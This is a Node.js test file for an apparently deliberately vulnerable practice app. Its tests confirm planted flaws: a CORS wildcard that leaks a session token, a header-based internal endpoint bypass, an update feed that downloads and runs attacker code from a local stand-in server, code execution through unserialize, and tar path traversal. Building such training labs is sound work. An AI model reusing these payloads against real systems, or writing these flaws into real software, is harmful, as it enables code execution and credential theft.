'use strict';
// Proves the advanced flaws (17-28) behave as the challenges describe.
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');
const http = require('http');

const vault = require('../lib/vault');
const tar = require('../lib/tar');
const { unserialize, FUNC } = require('../lib/serialize');
const cloud = require('../lib/cloud');
const companion = require('../lib/companion');
const updater = require('../lib/updater');

const ROOT = path.join(__dirname, '..');
const base = fs.mkdtempSync(path.join(os.tmpdir(), 'forgenotes-adv-'));
const { p, state } = vault.init(base);
const logs = [];
const log = (type, message, extra = {}) => logs.push({ type, message, ...extra });

function request(port, pathName, { method = 'GET', headers = {}, body } = {}) {
  return new Promise((resolve, reject) => {
    const req = http.request({ host: '127.0.0.1', port, path: pathName, method, headers }, (res) => {
      let b = '';
      res.on('data', (c) => { b += c; });
      res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body: b }));
    });
    req.on('error', reject);
    if (body) req.write(body);
    req.end();
  });
}

function tarEntry(name, content) {
  const h = Buffer.alloc(512);
  h.write(name, 0, 100);
  h.write('0000644\0', 100); h.write('0000000\0', 108); h.write('0000000\0', 116);
  h.write(content.length.toString(8).padStart(11, '0') + '\0', 124);
  h.write('00000000000\0', 136);
  h.write('        ', 148);
  h.write('0', 156);
  h.write('ustar\0', 257); h.write('00', 263);
  let sum = 0; for (const b of h) sum += b;
  h.write(sum.toString(8).padStart(6, '0') + '\0 ', 148);
  const data = Buffer.alloc(Math.ceil(content.length / 512) * 512);
  data.write(content);
  return Buffer.concat([h, data]);
}

let cloudSrv, compSrv;
test.before(async () => {
  cloudSrv = cloud.start(ROOT, { flags: state.flags, log });
  compSrv = companion.start({
    listNotes: () => [{ id: 'n1', title: 't' }],
    addNote: (n) => ({ id: 'c1', ...n }),
    sessionInfo: () => ({ user: 'pallavi', token: state.flags['17'] }),
    openPath: () => {},
    log,
  });
  await new Promise((r) => setTimeout(r, 200));
});
test.after(() => { cloudSrv.close(); compSrv.close(); });

test('C17: clipper API sends CORS * and leaks the session token', async () => {
  const r = await request(41414, '/api/v1/notes', { headers: { Origin: 'https://evil.example' } });
  assert.equal(r.headers['access-control-allow-origin'], '*');
  assert.equal(JSON.parse(r.body).session.token, state.flags['17']);
});

test('C20: internal endpoint refuses browsers but answers the preview fetcher header', async () => {
  assert.equal((await request(41415, '/internal/license')).status, 403);
  const r = await request(41415, '/internal/license', { headers: { 'X-Forge-Internal': '1' } });
  assert.ok(r.body.includes(state.flags['20']));
});

test('C19: official update installs; a foreign feed runs attacker code', async () => {
  let claimed = 0;
  const installer = { log() {}, claim() { claimed++; } };
  const ok = await updater.check('http://127.0.0.1:41415/updates/latest.json', path.join(base, 'updates'), installer);
  assert.equal(ok.version, '1.0.1');
  const evil = http.createServer((req, res) => {
    if (req.url === '/latest.json') { res.end(JSON.stringify({ version: '9.9.9', url: 'http://127.0.0.1:8099/p.js' })); return; }
    res.end("module.exports = (i) => i.claim();");
  }).listen(8099, '127.0.0.1');
  await new Promise((r) => setTimeout(r, 100));
  const r = await updater.check('http://127.0.0.1:8099/latest.json', path.join(base, 'updates'), installer);
  evil.close();
  assert.equal(r.version, '9.9.9');
  assert.equal(claimed, 1);
});

test('C27: a tampered analytics.js is detected when served', async () => {
  const f = path.join(ROOT, 'attacker', 'cdn', 'analytics.js');
  const original = fs.readFileSync(f);
  try {
    fs.writeFileSync(f, original + '\n/* tampered */');
    await request(41415, '/cdn/analytics.js');
    assert.ok(logs.some((l) => l.flag === state.flags['27']));
  } finally {
    fs.writeFileSync(f, original);
  }
});

test('C21: an IIFE in a bundle runs during unserialize', () => {
  global.__ran = false;
  unserialize(JSON.stringify({ notes: [], x: `${FUNC}function(){ global.__ran = true; }()` }));
  assert.equal(global.__ran, true);
});

test('C22: tar entries with ../ land outside the attachments folder', () => {
  let escaped = null;
  const pack = Buffer.concat([tarEntry('ok.txt', 'fine'), tarEntry('../plugins/slip.js', 'module.exports=()=>{}'), Buffer.alloc(1024)]);
  const w = tar.extract(pack, p.attachments, (name) => { escaped = name; });
  assert.equal(w.length, 2);
  assert.equal(escaped, '../plugins/slip.js');
  assert.ok(fs.existsSync(path.join(p.plugins, 'slip.js')));
});

test('C26 and C28 seeds exist', () => {
  assert.equal(fs.readFileSync(path.join(p.vault, 'flag-26.txt'), 'utf8').trim(), state.flags['26']);
  const notes = JSON.parse(fs.readFileSync(p.notes, 'utf8'));
  assert.ok(notes.admin.some((n) => n.body.includes(state.flags['28'])));
  const users = JSON.parse(fs.readFileSync(p.users, 'utf8'));
  assert.match(users.admin.hash, /^[0-9a-f]{32}$/);
});
